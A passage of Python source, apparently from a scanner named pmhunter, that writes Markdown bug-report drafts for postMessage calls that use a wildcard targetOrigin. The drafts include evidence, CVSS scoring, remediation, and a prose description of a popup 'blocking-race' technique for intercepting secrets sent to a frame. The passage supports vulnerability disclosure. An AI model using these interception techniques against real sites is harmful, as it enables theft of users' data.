                + (" carrying " + ", ".join(x.sensitive_hints[:3]) if x.sensitive_hints else ""),
                U.clamp(x.asset_url, 60), x.line))
    lines.append("")

    for s in scans:
        ctx = s.ctx
        lines += ["", "---", "", f"## Target: {s.target}", ""]
        if ctx is not None:
            lines += [
                f"- Final URL: {ctx.final_url or s.target}  (HTTP {ctx.status})",
                f"- Title: {ctx.title or '-'}",
                f"- Framing: **{'framable' if ctx.framable else 'not framable'}** "
                f"({ctx.framable_reason})",
                f"- X-Frame-Options: `{ctx.xfo or '-'}`  |  CSP frame-ancestors: "
                f"`{ctx.frame_ancestors or '-'}`",
                f"- CSP: {ctx.csp_note}",
                f"- Set-Cookie SameSite: {ctx.cookies_samesite or '-'}",
                "",
            ]
        lines.append(f"- JavaScript assets analysed: {len(s.assets)}")
        if s.runtime_listeners:
            lines.append(f"- Runtime-registered message handlers observed: "
                         f"{len(s.runtime_listeners)}")
        lines.append("")
        for l in s.sorted_listeners():
            lines += ["", submission_draft(l, s)]
        for x in s.senders:
            lines += ["", _sender_markdown(x, s)]
    return "\n".join(lines) + "\n"


def _sender_race_note(x, scan) -> str:
    """Point at the blocking-race page when one was generated for this sender."""
    if not any("_blocking-race" in os.path.basename(p)
               for p in scan.poc_files.get(x.fid, [])):
        return ""
    return ("\nThe message is aimed at a frame the page creates itself, so there is a "
            "second route when the target refuses framing: the blocking-race page "
            "opens it as a popup, stalls its event loop inside a synchronous gadget "
            "reachable from its own message handler, and navigates the child frame to "
            "the attacker origin in the window between the frame being created and the "
            "secret being posted into it. It needs such a gadget in the target's own "
            "handler - without one, only the framable route applies.\n")


def _sender_markdown(x, scan) -> str:
    target = scan.ctx.final_url if scan.ctx and scan.ctx.final_url else scan.target
    poc = ", ".join(os.path.basename(p) for p in scan.poc_files.get(x.fid, []))
    return f"""## postMessage sent with a wildcard targetOrigin ({x.severity})

**Severity:** {x.severity} (CVSS 3.1 {x.cvss_score} - `{x.cvss}`)
**Weakness:** CWE-201 - information exposure through sent data
**Affected:** {target}
**Code:** {x.asset_url} (line {x.line})

### Evidence

```javascript
{x.evidence}
```

Sensitive-looking fields: {', '.join(x.sensitive_hints) or 'none detected statically'}

### Why it matters

`postMessage(data, '*')` tells the browser to deliver the message to whatever
document currently occupies the target window. If that window is one an attacker
can navigate - a nested iframe on a framable page, a popup they opened, or their
own opener - the message is delivered to them instead.

### Steps to reproduce

Open the generated PoC ({poc or 'wildcard-leak'}) from the pmhunter collector: it
frames the target, navigates the nested receiver frame to the attacker origin and
prints whatever the target sends.
{_sender_race_note(x, scan)}

### Remediation

Replace `'*'` with the exact expected origin:

    child.postMessage(payload, 'https://expected.example.com');
"""
